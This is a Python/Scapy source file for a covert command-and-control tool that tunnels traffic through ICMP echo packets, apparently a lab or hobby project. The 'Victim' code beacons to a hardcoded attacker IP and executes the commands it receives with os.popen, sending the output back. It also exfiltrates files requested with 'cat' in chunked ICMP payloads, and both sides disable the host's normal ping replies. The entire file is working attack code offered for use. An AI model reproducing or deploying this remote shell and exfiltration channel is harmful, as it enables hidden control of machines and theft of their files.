# Need to run as sudo for raw socket access and ICMP manipulation

from scapy.layers.inet import *
from scapy.all import *
from enum import Enum
import sys
import os

# Commands constants
class commands(Enum):
    BEACON = 1
    COMMAND = 2
    FILE_TRANSFER = 3

# Constants and configurations
ICMP_MTU = 1200  # Chunk size
ATTACKER_IP = "10.10.2.43"  # Attacker IP
VICTIM_SEQUENCE_NUMBER = 0x2
SERVER_SEQUENCE_NUMBER = 0x2
BEACON_ID = 60324
COMMAND_ID = 60325
ACK_ID = 60326
FILE_TRANSFER_ID = 60327



class Attacker:
    def __init__(self):
        try:
            os.system('echo "1" > /proc/sys/net/ipv4/icmp_echo_ignore_all')
            self.file_buffer = b''
            self.expected_chunk = 1  # Track expected chunk number
            self.current_transfer_id = None  # Track ongoing transfer
        except:
            print("Run as sudo")
            sys.exit()

    def __del__(self):
        os.system('echo "0" > /proc/sys/net/ipv4/icmp_echo_ignore_all')

    def check_packet(self, pkts):
        if not pkts:
            return None
            
        # Get first packet from sniff result
        pkt = pkts[0]
        
        if not pkt.haslayer(ICMP):
            return None
            
        if pkt[ICMP].type == 8:
            if pkt[ICMP].id == BEACON_ID:
                return commands.BEACON
            elif pkt[ICMP].id == COMMAND_ID:
                return commands.COMMAND
            elif pkt[ICMP].id == FILE_TRANSFER_ID:
                return commands.FILE_TRANSFER
        return None

    def beacon_handler(self, pkts):
        global SERVER_SEQUENCE_NUMBER
        pkt = pkts[0]
        command = input("Enter command (or 'cat <file>' to transfer): ")
        send(IP(dst=pkt[IP].src)/ICMP(type=0, id=BEACON_ID, seq=SERVER_SEQUENCE_NUMBER)/command, verbose=False)
        SERVER_SEQUENCE_NUMBER += 1

    def answer_handler(self, pkts):
        global SERVER_SEQUENCE_NUMBER
        pkt = pkts[0]
        if pkt.haslayer(Raw):
            payload = pkt[Raw].load.decode('utf-8', errors='ignore')
            print(f"Victim response:\n{payload}")
        SERVER_SEQUENCE_NUMBER += 1
        
        
        
    def file_transfer_handler(self, pkts, file_path):
        if not pkts or len(pkts) == 0:
            return
            
        pkt = pkts[0]
        
        if not pkt.haslayer(ICMP) or not pkt.haslayer(Raw):
            return
            
        # Initialize new transfer as needed
        if self.current_transfer_id is None:
            self.current_transfer_id = pkt[ICMP].id
            self.expected_chunk = 1
            self.file_buffer = b''
            print(f"Starting new file transfer (ID: {self.current_transfer_id})")
        
        if pkt[ICMP].id != self.current_transfer_id:
            return
            
        chunk_num = pkt[ICMP].seq
        
        # Send ACK for the chunk
        ack = IP(dst=pkt[IP].src)/ICMP(type=0, id=self.current_transfer_id, seq=chunk_num)
        send(ack, verbose=False)
        
        # Store chunk data
        self.file_buffer += pkt[Raw].load
        print(f"Received chunk {chunk_num} ({len(pkt[Raw].load)} bytes)")
        
        # Check for transfer completion
        if len(pkt[Raw].load) < ICMP_MTU or b"EOF_MARKER" in pkt[Raw].load:
            try:
                with open(file_path, "wb") as f:
                    f.write(self.file_buffer.replace(b"EOF_MARKER", b""))
                print(f"File saved to {file_path} ({len(self.file_buffer)} bytes)")
            except Exception as e:
                print(f"File save error: {str(e)}")
            
            # Transfer state cleanup
            self.current_transfer_id = None
            self.file_buffer = b''
            self.expected_chunk = 1
            
            

class Victim:
    def __init__(self):
        try:
            os.system('echo "1" > /proc/sys/net/ipv4/icmp_echo_ignore_all')
        except:
            print("Run as sudo")
            sys.exit()

    def __del__(self):
        os.system('echo "0" > /proc/sys/net/ipv4/icmp_echo_ignore_all')

    def check_packet(self, pkts):
        if not pkts or len(pkts) == 0:  # Check if packet list is empty
            return None
            
        pkt = pkts[0]  # Get the first packet
        
        if not pkt.haslayer(ICMP):
            return None
            
        if pkt[ICMP].type == 0:
            if pkt[ICMP].id == BEACON_ID:
                return commands.BEACON
            elif pkt[ICMP].id == COMMAND_ID:
                return commands.COMMAND
            elif pkt[ICMP].id == FILE_TRANSFER_ID:
                return commands.FILE_TRANSFER
        return None



    def beacon(self):
        global VICTIM_SEQUENCE_NUMBER
        try:
            send(IP(dst=ATTACKER_IP)/ICMP(type=8, id=BEACON_ID, seq=VICTIM_SEQUENCE_NUMBER), 
                 verbose=False)
            VICTIM_SEQUENCE_NUMBER += 1
        except Exception as e:
            print(f"[!] Beacon error: {str(e)}")
            


    def command_handler(self, pkts):
        if not pkts or len(pkts) == 0:
            return
            
        pkt = pkts[0]
        
        if not pkt.haslayer(Raw):
            print("No command payload received")
            return
            
        try:
            command = pkt[Raw].load.decode('utf-8')
            print(f"Executing: {command}")
            
            # Send initial ACK
            send(IP(dst=ATTACKER_IP)/ICMP(type=8, id=ACK_ID, seq=1), verbose=False)
            
            if command.startswith("cat "):
                # File transfer handling
                _, file_path = command.split(maxsplit=1)
                try:
                    with open(file_path, "rb") as f:
                        data = f.read() + b"EOF_MARKER"
                    print(f"Read {len(data)} bytes from {file_path}")
                    
                    chunk_size = ICMP_MTU
                    transfer_id = FILE_TRANSFER_ID
                    chunk_base = 1
                    
                    for i in range(0, len(data), chunk_size):
                        chunk = data[i:i+chunk_size]
                        chunk_num = chunk_base + (i // chunk_size)
                        
                        for attempt in range(3):
                            pkt = IP(dst=ATTACKER_IP)/ICMP(
                                type=8,
                                id=transfer_id,
                                seq=chunk_num
                            )/chunk
                            send(pkt, verbose=False)
                            
                            ack_timeout = 3 if attempt == 0 else 5
                            ack_filter = f"icmp and host {ATTACKER_IP} and icmp[icmptype] == icmp-echoreply"
                            ack_pkts = sniff(filter=ack_filter, timeout=ack_timeout, count=1)
                            
                            if (ack_pkts and 
                                ack_pkts[0].haslayer(ICMP) and
                                ack_pkts[0][ICMP].id == transfer_id and
                                ack_pkts[0][ICMP].seq == chunk_num):
                                print(f"ACK received for chunk {chunk_num}")
                                break
                            else:
                                print(f"Retrying chunk {chunk_num} (attempt {attempt+1})")
                                time.sleep(1)
                        else:
                            print(f"Failed to send chunk {chunk_num}")
                            return
                            
                except Exception as e:
                    error_msg = f"Error: {str(e)}".encode()
                    send(IP(dst=ATTACKER_IP)/ICMP(type=8, id=COMMAND_ID)/error_msg, verbose=False)
            else:
                # Regular command handling
                try:
                    output = os.popen(command).read()
                    if not output:
                        output = f"Command executed: {command}"
                    
                    # Send output in a single response (no chunking for commands)
                    send(
                        IP(dst=ATTACKER_IP)/ICMP(
                            type=8,
                            id=COMMAND_ID,
                            seq=1
                        )/output.encode(),
                        verbose=False
                    )
                except Exception as e:
                    error_msg = f"Error: {str(e)}".encode()
                    send(IP(dst=ATTACKER_IP)/ICMP(type=8, id=COMMAND_ID)/error_msg, verbose=False)
            
            print("Command execution complete")
            
        except Exception as e:
            print(f"Error: {str(e)}")
            
            
            
                
            
def main():
    position = input("Enter ('attacker' or 'victim'): ").strip().lower()
    if position == "attacker":
        print("Running as Attacker")
        attacker = Attacker()
        while True:
            try:
                pkts = sniff(filter="icmp", count=1, timeout=30)
                if pkts:
                    cmd = attacker.check_packet(pkts)
                    if cmd == commands.BEACON:
                        attacker.beacon_handler(pkts)
                    elif cmd == commands.COMMAND:
                        attacker.answer_handler(pkts)
                    elif cmd == commands.FILE_TRANSFER:
                        attacker.file_transfer_handler(pkts, "./downloaded_file")
            except KeyboardInterrupt:
                break

    elif position == "victim":
        print("Running as Victim")
        victim = Victim()
        while True:
            try:
                victim.beacon()
                pkts = sniff(filter="icmp", count=1, timeout=10)
                if pkts:
                    cmd = victim.check_packet(pkts)
                    if cmd == commands.BEACON:
                        victim.command_handler(pkts)
            except KeyboardInterrupt:
                break

    print("Exiting.")
    sys.exit(0)

if __name__ == "__main__":
    main()